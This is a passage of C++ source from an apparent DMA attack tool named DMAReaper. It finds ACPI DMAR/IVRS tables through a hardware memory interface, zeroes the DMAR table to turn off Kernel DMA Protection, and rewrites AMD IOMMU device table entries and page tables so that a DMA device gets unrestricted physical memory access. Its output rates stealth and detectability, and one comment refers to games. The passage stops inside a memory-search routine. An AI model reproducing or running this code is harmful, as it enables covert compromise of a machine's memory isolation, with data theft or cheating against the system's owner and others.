        Print("[+] %s has %u table entries\n", useXsdt ? "XSDT" : "RSDT", entryCount);

        // Determine target signatures based on CPU type
        bool lookForDmar = (m_config.cpuType == CpuType::Intel || m_config.cpuType == CpuType::Auto);
        bool lookForIvrs = (m_config.cpuType == CpuType::AMD || m_config.cpuType == CpuType::Auto);

        Print("[*] Looking for: %s%s%s\n",
            lookForDmar ? "DMAR (Intel VT-d)" : "",
            (lookForDmar && lookForIvrs) ? " and " : "",
            lookForIvrs ? "IVRS (AMD-Vi)" : "");

        for (uint32_t i = 0; i < entryCount; i++) {
            uint64_t subtablePtr = 0;

            if (useXsdt) {
                // XSDT uses 64-bit pointers
                subtablePtr = ReadU64(entryBase + i * 8);
            } else {
                // RSDT uses 32-bit pointers
                subtablePtr = ReadU32(entryBase + i * 4);
            }

            if (subtablePtr == 0 || subtablePtr == 0xFFFFFFFFFFFFFFFFULL) {
                continue;
            }

            uint8_t sig[4];
            if (!ReadBytes(subtablePtr, 4, sig)) {
                continue;
            }

            char sigStr[5] = { 0 };
            memcpy(sigStr, sig, 4);

            if (lookForDmar && strcmp(sigStr, "DMAR") == 0) {
                Print("\n[+] DMAR (Intel VT-d) table found at 0x%016llX\n", subtablePtr);

                // Read and display DMAR header
                ACPI_TABLE_HEADER header;
                if (ReadBytes(subtablePtr, sizeof(header), (uint8_t*)&header)) {
                    Print("[+] DMAR Length: %u bytes\n", header.Length);
                    Print("[+] DMAR Revision: %u\n", header.Revision);
                    Print("[+] DMAR OEM ID: %.6s\n", header.OEMID);
                    Print("[+] DMAR OEM Table ID: %.8s\n", header.OEMTableID);

                    // Read DMAR-specific fields
                    uint8_t hostAddrWidth = 0;
                    uint8_t flags = 0;
                    ReadBytes(subtablePtr + sizeof(ACPI_TABLE_HEADER), 1, &hostAddrWidth);
                    ReadBytes(subtablePtr + sizeof(ACPI_TABLE_HEADER) + 1, 1, &flags);
                    Print("[+] Host Address Width: %u bits\n", hostAddrWidth + 1);
                    Print("[+] Flags: 0x%02X\n", flags);

                    if (m_config.verbose && header.Length > 0 && header.Length < 4096) {
                        std::vector<uint8_t> tableData(header.Length);
                        if (ReadBytes(subtablePtr, header.Length, tableData.data())) {
                            Print("\n[+] DMAR Table Hexdump:\n\n");
                            Hexdump(tableData.data(), header.Length, subtablePtr);
                        }
                    }
                }

                return subtablePtr;
            }

            if (lookForIvrs && strcmp(sigStr, "IVRS") == 0) {
                Print("\n[+] IVRS (AMD-Vi) table found at 0x%016llX\n", subtablePtr);

                // Read and display IVRS header
                ACPI_TABLE_HEADER header;
                if (ReadBytes(subtablePtr, sizeof(header), (uint8_t*)&header)) {
                    Print("[+] IVRS Length: %u bytes\n", header.Length);
                    Print("[+] IVRS Revision: %u\n", header.Revision);
                    Print("[+] IVRS OEM ID: %.6s\n", header.OEMID);
                    Print("[+] IVRS OEM Table ID: %.8s\n", header.OEMTableID);

                    // Read IVRS-specific fields (IVInfo, Reserved)
                    uint32_t ivInfo = 0;
                    ReadBytes(subtablePtr + sizeof(ACPI_TABLE_HEADER), 4, (uint8_t*)&ivInfo);
                    Print("[+] IVInfo: 0x%08X\n", ivInfo);
                    Print("[+]   EFRSup: %s\n", (ivInfo & 0x01) ? "Yes" : "No");
                    Print("[+]   DMA Remap Support: %s\n", (ivInfo & 0x02) ? "Yes" : "No");
                    Print("[+]   ATS Support: %s\n", (ivInfo & (1 << 4)) ? "Yes" : "No");

                    if (m_config.verbose && header.Length > 0 && header.Length < 4096) {
                        std::vector<uint8_t> tableData(header.Length);
                        if (ReadBytes(subtablePtr, header.Length, tableData.data())) {
                            Print("\n[+] IVRS Table Hexdump:\n\n");
                            Hexdump(tableData.data(), header.Length, subtablePtr);
                        }
                    }
                }

                return subtablePtr;
            }
        }

        if (lookForDmar && lookForIvrs) {
            Print("[-] DMAR/IVRS table not found in RSDT\n");
        } else if (lookForDmar) {
            Print("[-] DMAR table not found in RSDT\n");
        } else {
            Print("[-] IVRS table not found in RSDT\n");
        }
        return 0;

    } catch (const std::exception& e) {
        Print("[-] Error finding DMAR from RSDP: %s\n", e.what());
        return 0;
    }
}

//-----------------------------------------------------------------------------
// Kill DMAR/IVRS
//-----------------------------------------------------------------------------

bool DMAReaper::KillDmarAcpi(uint64_t dmarPtr) {
    if (dmarPtr == 0) {
        Print("[!] No DMAR pointer provided to overwrite function\n");
        return false;
    }

    try {
        uint8_t zeroBytes[64] = { 0 };

        if (!LcWrite(m_hLC, dmarPtr, sizeof(zeroBytes), zeroBytes)) {
            Print("[!] DMAR overwrite failure\n");
            return false;
        }

        Print("[+] Overwrite successful\n");
        Print("[+] Kernel DMA Protection disabled\n");
        return true;

    } catch (const std::exception& e) {
        Print("[!] DMAR overwrite failure: %s\n", e.what());
        return false;
    }
}

//-----------------------------------------------------------------------------
// Efficient Unified Search - Scan memory once for all table types
//-----------------------------------------------------------------------------

uint64_t DMAReaper::SearchForAllTables(int maxAttempts) {
    Print("[*] Starting efficient unified search for ACPI tables\n");
    Print("[*] Scanning from 0x%016llX to 0x%016llX\n", m_config.minAddr, m_config.maxAddr);
    Print("[*] Looking for: EFI, RSDP, IVRS, DMAR\n");

    m_seenCandidates.clear();

    uint64_t foundIvrs = 0;
    uint64_t foundDmar = 0;
    uint64_t foundRsdp = 0;
    uint64_t foundEfi = 0;

    // First, search for RSDP in the BIOS ROM area (0xE0000-0xFFFFF)
    // This is the standard location for RSDP on legacy BIOS and many UEFI systems
    Print("[*] Checking BIOS ROM area (0xE0000-0xFFFFF) for RSDP...\n");
    for (uint64_t addr = 0xE0000; addr < 0x100000; addr += 16) {
        uint8_t buf[36];  // RSDP is 20 bytes (ACPI 1.0) or 36 bytes (ACPI 2.0+)
        if (!ReadBytes(addr, sizeof(buf), buf)) {
            continue;
        }

        if (memcmp(buf, RSDP_SIG, RSDP_SIG_SIZE) == 0) {
            // Validate checksum
            uint8_t sum = 0;
            for (int i = 0; i < 20; i++) {
                sum += buf[i];
            }
            if (sum == 0) {
                ACPI_RSDP* rsdp = (ACPI_RSDP*)buf;
                Print("[+] RSDP found in BIOS ROM at 0x%016llX (Revision: %u)\n", addr, rsdp->Revision);
                foundRsdp = addr;

                // Try to get DMAR/IVRS from RSDP immediately
                uint64_t iommuTable = FindDmarFromRsdp(foundRsdp);
                if (iommuTable != 0) {
                    // Check if it's IVRS or DMAR
                    uint8_t sig[4];
                    if (ReadBytes(iommuTable, 4, sig)) {
                        if (memcmp(sig, "IVRS", 4) == 0) {
                            Print("[+] Found IVRS via RSDP path\n");
                            return iommuTable;
                        } else if (memcmp(sig, "DMAR", 4) == 0) {
                            Print("[+] Found DMAR via RSDP path\n");
                            return iommuTable;
                        }
                    }
                }
                break;  // Found RSDP, continue with normal search
            }
        }
    }

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        // Prepare scatter read addresses
        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }

        if (batchAddrs.empty()) break;

        uint64_t rangeEnd = batchAddrs.back() + PAGE_SIZE;
        Debug("[*] Scanning range: 0x%016llX - 0x%016llX\n", baseAddr, rangeEnd);

        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            // Allocate scatter MEMs
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) {
                continue;
            }

            // Set addresses
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            // Perform scatter read
            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            // Check results for ALL signatures in ONE pass
            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < 8) {
                    continue;
                }

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                // Search for all signatures in this page
                for (DWORD offset = 0; offset + 8 <= dataLen; offset++) {
                    // Check for IVRS (highest priority - AMD IOMMU table)
                    if (foundIvrs == 0 && offset + 4 <= dataLen && memcmp(data + offset, "IVRS", 4) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);

                            // Validate ACPI table structure
                            if (offset + sizeof(ACPI_TABLE_HEADER) <= dataLen) {
                                ACPI_TABLE_HEADER* hdr = (ACPI_TABLE_HEADER*)(data + offset);
                                if (hdr->Length >= sizeof(ACPI_TABLE_HEADER) && hdr->Length < 0x10000) {
                                    Print("\n[+] IVRS table found at 0x%016llX (Length: %u)\n", absAddr, hdr->Length);
                                    foundIvrs = absAddr;

                                    // IVRS found - this is what we need for AMD!
                                    LcMemFree(ppMEMs);
                                    Print("[+] Search complete - IVRS found (AMD IOMMU table)\n");
                                    return foundIvrs;
                                }
                            }
                        }
                    }

                    // Check for DMAR (highest priority - Intel IOMMU table)
                    if (foundDmar == 0 && offset + 4 <= dataLen && memcmp(data + offset, "DMAR", 4) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);

                            // Validate ACPI table structure
                            if (offset + sizeof(ACPI_TABLE_HEADER) <= dataLen) {
                                ACPI_TABLE_HEADER* hdr = (ACPI_TABLE_HEADER*)(data + offset);
                                // Check length is reasonable and table fits in readable data
                                if (hdr->Length >= sizeof(DMAR_HEADER) && hdr->Length < 0x10000) {
                                    // Validate ACPI checksum if we can read the whole table
                                    bool checksumValid = false;
                                    if (hdr->Length <= dataLen - offset) {
                                        uint8_t sum = 0;
                                        for (uint32_t j = 0; j < hdr->Length; j++) {
                                            sum += data[offset + j];
                                        }
                                        checksumValid = (sum == 0);
                                    }

                                    if (checksumValid) {
                                        Print("\n[+] DMAR table found at 0x%016llX (Length: %u, Checksum: OK)\n", absAddr, hdr->Length);
                                        foundDmar = absAddr;

                                        // DMAR found - this is what we need for Intel!
                                        LcMemFree(ppMEMs);
                                        Print("[+] Search complete - DMAR found (Intel VT-d table)\n");
                                        return foundDmar;
                                    } else {
                                        Debug("[!] DMAR candidate at 0x%016llX - checksum invalid or incomplete read\n", absAddr);
                                    }
                                }
                            }
                        }
                    }

                    // Check for RSDP (Root System Description Pointer)
                    // RSDP must be on 16-byte boundary
                    if (foundRsdp == 0 && (offset & 0xF) == 0 && offset + RSDP_SIG_SIZE <= dataLen &&
                        memcmp(data + offset, RSDP_SIG, RSDP_SIG_SIZE) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);

                            // Validate RSDP checksum
                            ACPI_RSDP* rsdp = (ACPI_RSDP*)(data + offset);
                            uint8_t sum = 0;
                            if (offset + 20 <= dataLen) {
                                for (size_t j = 0; j < 20; j++) {
                                    sum += data[offset + j];
                                }
                                if (sum == 0) {
                                    Print("\n[+] RSDP found at 0x%016llX (Revision: %u)\n", absAddr, rsdp->Revision);
                                    foundRsdp = absAddr;
                                }
                            }
                        }
                    }

                    // Check for EFI System Table
                    if (foundEfi == 0 && offset + EFI_SIG_SIZE <= dataLen &&
                        memcmp(data + offset, EFI_SIG, EFI_SIG_SIZE) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);
                            if (ExtractExitBootServices(data + offset, dataLen - offset, absAddr)) {
                                Print("\n[+] EFI System Table found at 0x%016llX\n", absAddr);
                                foundEfi = absAddr;
                            }
                        }
                    }
                }
            }

            LcMemFree(ppMEMs);
        }
    }

    // Priority order: IVRS/DMAR (direct IOMMU table) > RSDP > EFI
    if (foundIvrs != 0) {
        Print("\n[+] Best result: IVRS at 0x%016llX (AMD IOMMU table)\n", foundIvrs);
        return foundIvrs;
    }
    if (foundDmar != 0) {
        Print("\n[+] Best result: DMAR at 0x%016llX (Intel VT-d table)\n", foundDmar);
        return foundDmar;
    }
    if (foundRsdp != 0) {
        Print("\n[+] Found RSDP at 0x%016llX - parsing for IOMMU table...\n", foundRsdp);
        uint64_t iommuTable = FindDmarFromRsdp(foundRsdp);
        if (iommuTable != 0) {
            return iommuTable;
        }
    }
    if (foundEfi != 0) {
        Print("\n[+] Found EFI at 0x%016llX - parsing for RSDP...\n", foundEfi);
        uint64_t rsdpPtr = FindAcpiVendorTable(foundEfi);
        if (rsdpPtr != 0) {
            uint64_t iommuTable = FindDmarFromRsdp(rsdpPtr);
            if (iommuTable != 0) {
                return iommuTable;
            }
        }
    }

    Print("\n[!] No IOMMU tables found in scanned memory\n");
    return 0;
}

//-----------------------------------------------------------------------------
// Main Run Function
//-----------------------------------------------------------------------------

bool DMAReaper::Run() {
    Print("%s", BANNER);

    // Use efficient unified search - scans memory once for all table types
    uint64_t iommuTablePtr = SearchForAllTables(m_config.intensity);

    if (iommuTablePtr == 0) {
        Print("[!] IOMMU table not found, aborting.\n");
        return false;
    }

    // Parse IVRS table if AMD
    if (m_config.cpuType == CpuType::AMD || m_config.cpuType == CpuType::Auto) {
        // Check if it's IVRS by reading signature
        uint8_t sig[4];
        if (ReadBytes(iommuTablePtr, 4, sig)) {
            if (memcmp(sig, "IVRS", 4) == 0) {
                ParseIvrsTable(iommuTablePtr);
            }
        }
    }

    return true;
}

//-----------------------------------------------------------------------------
// Memory Write Helpers
//-----------------------------------------------------------------------------

bool DMAReaper::WriteBytes(uint64_t addr, size_t size, const uint8_t* buffer) {
    if (!m_hLC) return false;

    DWORD cbWritten = 0;
    if (!LcWrite(m_hLC, addr, (DWORD)size, (PBYTE)buffer)) {
        Debug("[-] Failed to write %zu bytes at 0x%llX\n", size, addr);
        return false;
    }

    Debug("[+] Wrote %zu bytes at 0x%llX\n", size, addr);
    return true;
}

bool DMAReaper::WriteU64(uint64_t addr, uint64_t value) {
    return WriteBytes(addr, sizeof(uint64_t), (const uint8_t*)&value);
}

bool DMAReaper::WriteU32(uint64_t addr, uint32_t value) {
    return WriteBytes(addr, sizeof(uint32_t), (const uint8_t*)&value);
}

//-----------------------------------------------------------------------------
// IOMMU MMIO Register Access
//-----------------------------------------------------------------------------

bool DMAReaper::ReadIommuMmio(uint64_t mmioBase) {
    Print("\n");
    Print("============================================================\n");
    Print("  AMD IOMMU MMIO Register Dump\n");
    Print("============================================================\n");
    Print("  MMIO Base Address: 0x%016llX\n", mmioBase);
    Print("============================================================\n\n");

    // Read key MMIO registers
    uint32_t devTableBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
    uint32_t devTableBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH);
    uint32_t controlReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::CONTROL);
    uint32_t cmdBufBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_LOW);
    uint32_t cmdBufBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_HIGH);
    uint32_t eventLogBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_BASE_LOW);
    uint32_t eventLogBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_BASE_HIGH);
    uint32_t exclBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::EXCL_BASE_LOW);
    uint32_t exclBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::EXCL_BASE_HIGH);
    uint32_t exclLimit = ReadU32(mmioBase + AMD_IOMMU_MMIO::EXCL_RANGE_LIMIT);

    uint64_t devTableBase = ((uint64_t)devTableBaseHigh << 32) | devTableBaseLow;
    uint64_t cmdBufBase = ((uint64_t)cmdBufBaseHigh << 32) | cmdBufBaseLow;
    uint64_t eventLogBase = ((uint64_t)eventLogBaseHigh << 32) | eventLogBaseLow;
    uint64_t exclBase = ((uint64_t)exclBaseHigh << 32) | exclBaseLow;

    Print("  Device Table Base:     0x%016llX\n", devTableBase & 0xFFFFFFFFFFFFF000ULL);
    Print("  Command Buffer Base:   0x%016llX\n", cmdBufBase & 0xFFFFFFFFFFFFF000ULL);
    Print("  Event Log Base:        0x%016llX\n", eventLogBase & 0xFFFFFFFFFFFFF000ULL);
    Print("  Exclusion Base:        0x%016llX\n", exclBase & 0xFFFFFFFFFFFFF000ULL);
    Print("  Exclusion Limit:       0x%08X\n", exclLimit);
    Print("\n");

    Print("  Control Register:      0x%08X\n", controlReg);
    Print("    - IOMMU Enable:      %s\n", (controlReg & 0x1) ? "YES" : "NO");
    Print("    - HT Tunnel Enable:  %s\n", (controlReg & 0x2) ? "YES" : "NO");
    Print("    - Event Log Enable:  %s\n", (controlReg & 0x4) ? "YES" : "NO");
    Print("    - Event Int Enable:  %s\n", (controlReg & 0x8) ? "YES" : "NO");
    Print("    - Coherent:          %s\n", (controlReg & 0x10) ? "YES" : "NO");
    Print("    - Invalidate All:    %s\n", (controlReg & 0x20) ? "YES" : "NO");
    Print("    - Command Buf Enable:%s\n", (controlReg & 0x40) ? "YES" : "NO");
    Print("    - PPR Log Enable:    %s\n", (controlReg & 0x80) ? "YES" : "NO");
    Print("\n");

    return true;
}

uint64_t DMAReaper::GetDeviceTableBase(uint64_t mmioBase) {
    uint32_t devTableBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
    uint32_t devTableBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH);
    uint64_t devTableBase = ((uint64_t)devTableBaseHigh << 32) | devTableBaseLow;

    Debug("[*] MMIO DEV_TABLE_BASE_LOW (0x%llX): 0x%08X\n", mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW, devTableBaseLow);
    Debug("[*] MMIO DEV_TABLE_BASE_HIGH (0x%llX): 0x%08X\n", mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH, devTableBaseHigh);
    Debug("[*] Combined raw value: 0x%016llX\n", devTableBase);

    // Mask off size bits (lower 12 bits encode table size)
    uint64_t result = devTableBase & 0xFFFFFFFFFFFFF000ULL;
    Debug("[*] After masking (4KB aligned): 0x%016llX\n", result);

    return result;
}

bool DMAReaper::ReadDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, AMD_DEVICE_TABLE_ENTRY& dte) {
    // Each DTE is 32 bytes (256 bits)
    uint64_t dteAddr = deviceTableBase + (deviceId * sizeof(AMD_DEVICE_TABLE_ENTRY));

    if (!ReadBytes(dteAddr, sizeof(AMD_DEVICE_TABLE_ENTRY), (uint8_t*)&dte)) {
        Print("[-] Failed to read Device Table Entry for device %04X\n", deviceId);
        return false;
    }

    Debug("[+] Read DTE for device %04X from 0x%llX\n", deviceId, dteAddr);
    return true;
}

bool DMAReaper::WriteDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, const AMD_DEVICE_TABLE_ENTRY& dte) {
    // Each DTE is 32 bytes (256 bits)
    uint64_t dteAddr = deviceTableBase + (deviceId * sizeof(AMD_DEVICE_TABLE_ENTRY));

    if (!WriteBytes(dteAddr, sizeof(AMD_DEVICE_TABLE_ENTRY), (const uint8_t*)&dte)) {
        Print("[-] Failed to write Device Table Entry for device %04X\n", deviceId);
        return false;
    }

    Debug("[+] Wrote DTE for device %04X to 0x%llX\n", deviceId, dteAddr);
    return true;
}

bool DMAReaper::RestorePassthroughMode(uint64_t mmioBase, uint16_t deviceId) {
    Print("\n");
    Print("============================================================\n");
    Print("  AMD IOMMU Bypass - Restore Passthrough Mode\n");
    Print("============================================================\n");
    Print("  Target Device ID: %04X\n", deviceId);
    Print("  IOMMU MMIO Base:  0x%016llX\n", mmioBase);
    Print("============================================================\n\n");

    // Step 1: Get Device Table Base
    Print("[*] Step 1: Getting Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Device Table Base is NULL\n");
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Step 2: Read current DTE
    Print("[*] Step 2: Reading current Device Table Entry...\n");
    AMD_DEVICE_TABLE_ENTRY dte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
        return false;
    }

    Print("[+] Current DTE:\n");
    Print("    QWord0: 0x%016llX\n", dte.qword0);
    Print("    QWord1: 0x%016llX\n", dte.qword1);
    Print("    QWord2: 0x%016llX\n", dte.qword2);
    Print("    QWord3: 0x%016llX\n\n", dte.qword3);

    // Parse current state
    bool valid = (dte.qword0 & 0x1) != 0;
    bool translationValid = (dte.qword0 & 0x2) != 0;
    int pagingMode = (dte.qword0 >> 9) & 0x7;
    uint64_t pageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;

    Print("    Valid:              %s\n", valid ? "YES" : "NO");
    Print("    Translation Valid:  %s\n", translationValid ? "YES" : "NO");
    Print("    Paging Mode:        %d ", pagingMode);
    if (pagingMode == 0) {
        Print("(Passthrough - No protection)\n");
    } else {
        Print("(PROTECTED - %d-level page tables)\n", pagingMode);
    }
    Print("    Page Table Root:    0x%016llX\n\n", pageTableRoot);

    // Check if already in passthrough mode
    if (pagingMode == 0 && pageTableRoot == 0) {
        Print("[!] Device is already in passthrough mode (unprotected)\n");
        Print("[+] No bypass needed - device has full memory access\n");
        return true;
    }

    // Step 3: Create passthrough DTE (Direct overwrite - keep Valid=1)
    Print("[*] Step 3: Creating passthrough Device Table Entry...\n");
    Print("[*] NOTE: Using direct overwrite (NOT toggling Valid bit to avoid faults)\n\n");

    AMD_DEVICE_TABLE_ENTRY newDte;
    // Keep Valid=1, TV=1, but set Mode=0 and clear PageTableRoot
    newDte.qword0 = 0x0000000000000003; // Valid=1, TV=1, Mode=0, PageTableRoot=NULL
    newDte.qword1 = dte.qword1;         // Preserve interrupt settings
    newDte.qword2 = dte.qword2;         // Preserve other settings
    newDte.qword3 = 0;                  // Clear extended fields

    Print("[+] New DTE Configuration:\n");
    Print("    QWord0: 0x%016llX (Passthrough mode)\n", newDte.qword0);
    Print("    Valid:              YES\n");
    Print("    Translation Valid:  YES\n");
    Print("    Paging Mode:        0 (Passthrough - No translation)\n");
    Print("    Page Table Root:    NULL (Full memory access)\n\n");

    // Step 4: Write new DTE (single write - no Valid toggle!)
    Print("[*] Step 4: Writing passthrough DTE to Device Table...\n");
    if (!WriteDeviceTableEntry(deviceTableBase, deviceId, newDte)) {
        Print("[-] Failed to write passthrough DTE\n");
        return false;
    }
    Print("[+] Passthrough DTE written successfully\n\n");

    // Step 4.5: Write multiple times to help flush caches
    Print("[*] Step 4.5: Reinforcing write (multiple passes to help cache update)...\n");
    for (int i = 0; i < 10; i++) {
        WriteDeviceTableEntry(deviceTableBase, deviceId, newDte);
        Sleep(5); // Small delay between writes
    }
    Print("[+] Wrote DTE 10 additional times\n\n");

    // Step 5: Invalidate IOMMU cache
    Print("[*] Step 5: Invalidating IOMMU caches...\n");
    if (!InvalidateIommuCache(mmioBase)) {
        Print("[!] WARNING: Cache invalidation failed - changes may not take effect immediately\n");
    } else {
        Print("[+] IOMMU caches invalidated\n");
    }

    // Step 6: Verify
    Print("\n[*] Step 6: Verifying bypass...\n");
    AMD_DEVICE_TABLE_ENTRY verifyDte;
    if (ReadDeviceTableEntry(deviceTableBase, deviceId, verifyDte)) {
        int newMode = (verifyDte.qword0 >> 9) & 0x7;
        uint64_t newPageTableRoot = verifyDte.qword0 & 0x000FFFFFFFFFF000ULL;

        if (newMode == 0 && newPageTableRoot == 0) {
            Print("[+] BYPASS SUCCESSFUL!\n");
            Print("[+] Device %04X is now in passthrough mode\n", deviceId);
            Print("[+] DMA device has UNRESTRICTED memory access\n");
        } else {
            Print("[!] WARNING: DTE verification shows Mode=%d, PageTableRoot=0x%llX\n",
                  newMode, newPageTableRoot);
            Print("[!] Bypass may not have taken effect\n");
        }
    }

    Print("\n");
    Print("============================================================\n");
    Print("  Bypass Complete\n");
    Print("============================================================\n");
    Print("  Device %04X: IOMMU protection DISABLED\n", deviceId);
    Print("  Access level: FULL (all physical memory)\n");
    Print("  Detection risk: MEDIUM (DTE modification detectable)\n");
    Print("============================================================\n");
    Print("\n");

    return true;
}

//-----------------------------------------------------------------------------
// Attack Implementation - Option 2: Modify Page Tables
//-----------------------------------------------------------------------------

bool DMAReaper::AttackPageTable(uint64_t mmioBase, uint16_t deviceId) {
    Print("\n");
    Print("============================================================\n");
    Print("  AMD IOMMU Attack Implementation - Option 2\n");
    Print("  Modify Page Tables (Identity Mapping)\n");
    Print("============================================================\n");
    Print("  Target Device ID: %04X\n", deviceId);
    Print("  IOMMU MMIO Base:  0x%016llX\n", mmioBase);
    Print("============================================================\n\n");

    Print("[*] Step 1: Reading IOMMU MMIO registers...\n");
    if (!ReadIommuMmio(mmioBase)) {
        Print("[-] Failed to read IOMMU MMIO registers\n");
        return false;
    }

    Print("[*] Step 2: Locating Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Device Table Base is NULL\n");
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    Print("[*] Step 3: Reading Device Table Entry for device %04X...\n", deviceId);
    AMD_DEVICE_TABLE_ENTRY dte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
        return false;
    }

    Print("[+] Device Table Entry:\n");
    Print("    QWord0: 0x%016llX\n", dte.qword0);
    Print("    QWord1: 0x%016llX\n", dte.qword1);
    Print("    QWord2: 0x%016llX\n", dte.qword2);
    Print("    QWord3: 0x%016llX\n", dte.qword3);
    Print("\n");

    // Parse DTE fields according to AMD IOMMU Specification
    // QWord 0 format:
    //   [0]     V (Valid)
    //   [1]     TV (Translation Valid)
    //   [8:2]   Reserved
    //   [11:9]  Mode (Paging Mode: 0=disabled, 1-6=paging levels)
    //   [51:12] Host Page Table Root Pointer (physical address, 4KB aligned)
    //   [63:52] Reserved
    bool valid = (dte.qword0 & 0x1) != 0;
    bool translationValid = (dte.qword0 & 0x2) != 0;
    int pagingMode = (dte.qword0 >> 9) & 0x7;
    // Page Table Root is in qword0 bits [51:12], mask with 0x000FFFFFFFFFF000
    uint64_t pageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;

    Print("    Valid:              %s\n", valid ? "YES" : "NO");
    Print("    Translation Valid:  %s\n", translationValid ? "YES" : "NO");
    Print("    Paging Mode:        %d (", pagingMode);
    switch (pagingMode) {
        case 0: Print("No translation"); break;
        case 1: Print("1-level, 4KB pages"); break;
        case 2: Print("2-level, 4KB pages"); break;
        case 3: Print("3-level, 4KB pages"); break;
        case 4: Print("4-level, 4KB pages"); break;
        case 5: Print("5-level, 4KB pages"); break;
        case 6: Print("6-level, 4KB pages"); break;
        default: Print("Reserved"); break;
    }
    Print(")\n");
    Print("    Page Table Root:    0x%016llX\n", pageTableRoot);
    Print("\n");

    if (!translationValid) {
        Print("[!] Translation is not enabled for this device\n");
        Print("[!] Device may already have unrestricted DMA access\n");
        return true;
    }

    if (pageTableRoot == 0) {
        Print("[-] Page Table Root is NULL\n");
        return false;
    }

    Print("[*] Step 4: Modifying page tables to create identity mapping...\n");
    Print("[!] ATTACK IN PROGRESS:\n");
    Print("    1. Walking the page table hierarchy\n");
    Print("    2. Modifying PTEs to create identity mapping (VA == PA)\n");
    Print("    3. Setting all pages to R/W permissions\n");
    Print("    4. Result: IOMMU enabled but allows unrestricted DMA\n");
    Print("\n");

    // Execute the actual attack
    if (!ModifyPageTables(pageTableRoot, pagingMode)) {
        Print("[-] Page table modification failed\n");
        return false;
    }

    Print("\n[*] Step 5: Invalidating IOMMU caches...\n");
    if (!InvalidateIommuCache(mmioBase)) {
        Print("[!] WARNING: Cache invalidation failed - changes may not take effect immediately\n");
        Print("[!] The IOMMU may still use cached translations\n");
    } else {
        Print("[+] IOMMU caches invalidated successfully\n");
    }

    Print("\n[*] Attack complete\n");
    Print("\n");

    Print("============================================================\n");
    Print("  Attack Vector Summary (Option 2)\n");
    Print("============================================================\n");
    Print("  Stealthiness:    HIGH - IOMMU appears enabled\n");
    Print("  Detectability:   LOW - No ACPI changes, no register changes\n");
    Print("  Effectiveness:   HIGH - Full DMA access with identity mapping\n");
    Print("  Complexity:      HIGH - Requires page table traversal\n");
    Print("============================================================\n");
    Print("\n");

    return true;
}

//-----------------------------------------------------------------------------
// Attack Implementation - Option 3: Redirect to Custom Page Tables
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindUnusedPhysicalMemory() {
    // Find a region of physical memory that appears unused
    // We need ~2MB for our page tables
    //
    // IMPORTANT: The 1GB-2GB range (0x40000000-0x80000000) gets corrupted after
    // certain games run. We search in higher memory (above 4GB) where there's
    // typically more free space and less chance of interference.
    //
    // Search strategy:
    //   1. First try high memory (above 4GB) - safest
    //   2. Then try RAM_SIZE - 512MB region (near top of RAM)
    //   3. Fallback to a fixed address at 12GB mark

    Print("[*] Searching for unused physical memory region...\n");

    const uint64_t REGION_SIZE = 0x200000;   // 2MB needed

    // Calculate RAM size in bytes (use config or default to 16GB)
    uint64_t ramSizeBytes = m_config.ramSizeGB * (1ULL << 30);
    if (ramSizeBytes < (4ULL << 30)) {
        ramSizeBytes = 16ULL << 30;  // Default to 16GB if not set
    }

    // Strategy 1: Search high memory (4GB to RAM_SIZE - 1GB)
    // This region is typically less used by the OS kernel and games
    uint64_t highStart = 4ULL << 30;  // 4GB
